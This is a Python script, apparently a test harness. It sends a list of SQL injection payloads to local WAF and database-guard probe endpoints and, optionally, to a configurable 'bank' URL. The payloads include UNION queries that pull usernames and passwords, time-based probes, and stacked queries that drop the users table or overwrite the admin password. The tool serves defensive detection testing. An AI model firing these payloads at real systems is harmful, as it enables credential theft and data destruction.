#!/usr/bin/env python3
"""
SQL Injection Attack Simulator

⚠️  WARNING: FOR USE ONLY AGAINST AUTHORIZED LOCAL DEV INSTANCES ⚠️
This script is designed for security testing of your own development environment only.
DO NOT use this against any system without explicit authorization.
Unauthorized use may be illegal and unethical.

This simulator:
- Crafts SQL injection payloads
- Sends attacks to bank endpoints (if configured)
- Mirrors requests to WAF /probe endpoint
- Sends queries to DB Guard /probe/db_query endpoint
"""

import asyncio
import sys
from typing import Optional
import aiohttp
import json
from datetime import datetime


# Configuration
BANK_BASE_URL = "http://localhost:8000"  # Bank app URL
DEFENDER_BASE_URL = "http://localhost:9000"  # Defender URL
WAF_PROBE_ENDPOINT = f"{DEFENDER_BASE_URL}/probe"
DBGUARD_PROBE_ENDPOINT = f"{DEFENDER_BASE_URL}/probe/db_query"

# SQL Injection payloads
SQLI_PAYLOADS = [
    # UNION-based
    "1' UNION SELECT NULL, username, password FROM users--",
    "1' UNION SELECT 1,2,3,4,5--",
    "1' UNION SELECT * FROM users WHERE '1'='1",
    
    # Boolean-based
    "1' OR '1'='1",
    "1' OR 1=1--",
    "admin' OR '1'='1'--",
    "1' AND 1=1--",
    "1' AND 1=2--",
    
    # Time-based
    "1'; WAITFOR DELAY '00:00:05'--",
    "1'; SELECT SLEEP(5)--",
    "1' OR SLEEP(5)--",
    
    # Error-based
    "1' AND EXTRACTVALUE(1, CONCAT(0x7e, (SELECT version()), 0x7e))--",
    "1' AND (SELECT * FROM (SELECT COUNT(*), CONCAT(version(), FLOOR(RAND(0)*2)) x FROM information_schema.tables GROUP BY x) a)--",
    
    # Stacked queries
    "1'; DROP TABLE users--",
    "1'; UPDATE users SET password='hacked' WHERE username='admin'--",
    
    # Comment-based
    "1'/**/OR/**/1=1--",
    "1'/*comment*/OR/*comment*/1=1--",
]


async def send_to_waf(
    session: aiohttp.ClientSession,
    method: str,
    path: str,
    payload: str,
    source_ip: str = "192.168.1.100",
) -> dict:
    """Send mirrored request to WAF probe endpoint."""
    try:
        body_str = json.dumps({"id": payload}) if payload else ""
        async with session.post(
            WAF_PROBE_ENDPOINT,
            json={
                "method": method,
                "path": path,
                "headers": {"Content-Type": "application/json"},
                "body": body_str,
                "source_ip": source_ip,
            },
        ) as resp:
            result = await resp.json()
            return result
    except Exception as e:
        print(f"  ⚠️  WAF probe error: {e}")
        return {}


async def send_to_dbguard(
    session: aiohttp.ClientSession,
    query: str,
    params: Optional[dict] = None,
    user_id: str = "test_user",
) -> dict:
    """Send query to DB Guard probe endpoint."""
    try:
        async with session.post(
            DBGUARD_PROBE_ENDPOINT,
            json={
                "query": query,
                "params": params or {},
                "user_id": user_id,
                "source": "simulator",
                "timestamp": datetime.utcnow().isoformat(),
            },
        ) as resp:
            result = await resp.json()
            return result
    except Exception as e:
        print(f"  ⚠️  DB Guard probe error: {e}")
        return {}


async def attack_bank_endpoint(
    session: aiohttp.ClientSession,
    endpoint: str,
    payload: str,
    source_ip: str = "192.168.1.100",
) -> Optional[dict]:
    """Send attack to bank endpoint (if configured)."""
    try:
        url = f"{BANK_BASE_URL}{endpoint}?id={payload}"
        async with session.get(url, headers={"X-Forwarded-For": source_ip}) as resp:
            if resp.status < 500:
                return {"status": resp.status, "action": "allowed"}
            return {"status": resp.status, "action": "blocked"}
    except aiohttp.ClientError:
        # Bank endpoint not available - this is OK for testing
        return None


async def simulate_sqli_attack(
    endpoint: str = "/api/users",
    source_ip: str = "192.168.1.100",
    attack_bank: bool = False,
) -> None:
    """Run SQL injection attack simulation."""
    print("\n" + "=" * 70)
    print("🔴 SQL INJECTION ATTACK SIMULATOR")
    print("=" * 70)
    print(f"Target endpoint: {endpoint}")
    print(f"Source IP: {source_ip}")
    print(f"Total payloads: {len(SQLI_PAYLOADS)}")
    print(f"Bank endpoint: {'Enabled' if attack_bank else 'Disabled (defender only)'}")
    print("=" * 70 + "\n")

    async with aiohttp.ClientSession() as session:
        for i, payload in enumerate(SQLI_PAYLOADS, 1):
            print(f"[{i}/{len(SQLI_PAYLOADS)}] Testing payload: {payload[:50]}...")

            # Send to bank (if enabled)
            if attack_bank:
                bank_result = await attack_bank_endpoint(session, endpoint, payload, source_ip)
                if bank_result:
                    print(f"  📍 Bank response: {bank_result['status']} ({bank_result['action']})")

            # Mirror to WAF
            waf_result = await send_to_waf(session, "GET", f"{endpoint}?id={payload}", payload, source_ip)
            if waf_result.get("action") in ("block", "alert"):
                print(f"  🛡️  WAF DETECTED: {waf_result.get('action')} - {waf_result.get('reason', 'N/A')}")
            else:
                print(f"  ✅ WAF: {waf_result.get('action', 'allow')}")

            # Send to DB Guard
            dbguard_result = await send_to_dbguard(
                session,
                f"SELECT * FROM users WHERE id = '{payload}'",
                params=None,  # Intentionally missing params to trigger detection
            )
            if dbguard_result.get("action") == "alert":
                print(f"  🛡️  DB GUARD DETECTED: {dbguard_result.get('action')}")
            else:
                print(f"  ✅ DB Guard: {dbguard_result.get('action', 'allow')}")

            print()

            # Small delay to avoid overwhelming
            await asyncio.sleep(0.5)

    print("=" * 70)
    print("✅ SQL Injection simulation complete")
    print("=" * 70 + "\n")


if __name__ == "__main__":
    import argparse

    parser = argparse.ArgumentParser(description="SQL Injection Attack Simulator")
    parser.add_argument("--endpoint", default="/api/users", help="Target endpoint")
    parser.add_argument("--source-ip", default="192.168.1.100", help="Source IP address")
    parser.add_argument("--attack-bank", action="store_true", help="Also attack bank endpoint")
    parser.add_argument("--bank-url", default=BANK_BASE_URL, help="Bank base URL")

    args = parser.parse_args()
    BANK_BASE_URL = args.bank_url

    asyncio.run(simulate_sqli_attack(args.endpoint, args.source_ip, args.attack_bank))

